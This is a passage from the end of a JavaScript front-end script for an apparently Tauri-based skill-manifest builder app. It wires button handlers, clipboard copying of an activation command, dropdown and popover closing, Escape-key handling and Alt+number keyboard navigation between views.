        verified: true,
        pending_reasons: pend ? [pt() ? "Hook inativo ou MCP ausente [Simulado]." : "Hook inactive or MCP missing [Simulated]."] : [],
        activation_command: prev.activation_command,
        activation_mention: prev.activation_mention,
        stop_phrase: prev.stop_phrase
      };
    }
    renderManifestAndHook();
  };
  document.getElementById("btnCopyCmd").onclick = function () {
    if (state.writeResult && navigator.clipboard) {
      navigator.clipboard.writeText(state.writeResult.activation_command).catch(function () {});
      this.textContent = d().btnCopied;
    }
  };
  document.getElementById("btnRestoreExcluded").onclick = function () { state.builderSkills.forEach(function (s) { s.excluded = false; }); invalidateWrite(); renderAll(); };
  document.getElementById("btnToggleDock").onclick = function () { state.dockOpen = !state.dockOpen; renderAll(); };
  document.getElementById("btnOpenFullInv").onclick = function () {
    navigateToView("inventory", { invSubTab: "real", focusSelector: "#tabInvReal" });
  };
  document.getElementById("popBtnClose").onclick = function () {
    const prev = state.activePopoverTrigger;
    closePopover();
    if (prev) { suppressFocusOpen = true; prev.focus(); suppressFocusOpen = false; }
  };

  document.addEventListener("click", function (ev) {
    const dd = document.getElementById("catFilterDropdown");
    const ddList = document.getElementById("fltCatList");
    const ddBtn = document.getElementById("fltCatBtn");
    if (dd && ddList && !ddList.hidden && !dd.contains(ev.target)) {
      ddList.hidden = true;
      if (ddBtn) { ddBtn.setAttribute("aria-expanded", "false"); ddBtn.removeAttribute("aria-controls"); }
    }
  });

  document.addEventListener("keydown", function (ev) {
    if (ev.key === "Tab" && !popEl.hidden && state.popoverPinned) {
      const focusables = Array.from(popEl.querySelectorAll("button:not([disabled])"));
      if (focusables.length) {
        if (document.activeElement === state.activePopoverTrigger && !ev.shiftKey) { ev.preventDefault(); focusables[0].focus(); return; }
        if (popEl.contains(document.activeElement)) { ev.preventDefault(); focusables[0].focus(); return; }
      }
    }
    if (ev.key === "Escape") {
      hideBadgeTooltip();
      const ddList = document.getElementById("fltCatList");
      const ddBtn = document.getElementById("fltCatBtn");
      if (ddList && !ddList.hidden) {
        ev.preventDefault();
        ddList.hidden = true;
        if (ddBtn) { ddBtn.setAttribute("aria-expanded", "false"); ddBtn.removeAttribute("aria-controls"); ddBtn.focus(); }
        return;
      }
      const sb = document.getElementById("sidebar");
      if (sb.classList.contains("is-open")) {
        ev.preventDefault();
        sb.classList.remove("is-open");
        document.getElementById("btnMenuToggle").setAttribute("aria-expanded", "false");
        document.getElementById("btnMenuToggle").focus();
        return;
      }
      if (!popEl.hidden) {
        ev.preventDefault();
        const prev = state.activePopoverTrigger;
        closePopover();
        if (prev) { suppressFocusOpen = true; prev.focus(); suppressFocusOpen = false; }
        return;
      }
      if (state.manifestOpen) {
        ev.preventDefault();
        state.manifestOpen = false;
        renderManifestAndHook();
        document.getElementById("btnToggleManifest").focus();
        return;
      }
      const bCancelBatch = document.getElementById("btnQBatchCancel");
      if (state.queueBatchConfirmOpen && bCancelBatch) {
        ev.preventDefault();
        bCancelBatch.click();
        return;
      }
      const backBtn = document.getElementById("btnCatBack")
        || document.getElementById("btnQBack")
        || document.getElementById("btnSbBack")
        || document.getElementById("btnInvBack");
      if (backBtn) {
        ev.preventDefault();
        backBtn.click();
        return;
      }
    }
    if (ev.altKey && !ev.ctrlKey && !ev.metaKey) {
      const map = { "1": "builder", "2": "home", "3": "queue", "4": "inventory", "5": "settings" };
      if (map[ev.key]) {
        ev.preventDefault();
        const target = map[ev.key];
        navigateToView(target, { resetCatalogPage: true, focusSelector: '.side-btn[data-view="' + target + '"]' });
      }
    }
  });

  loadFromTauri();
})();
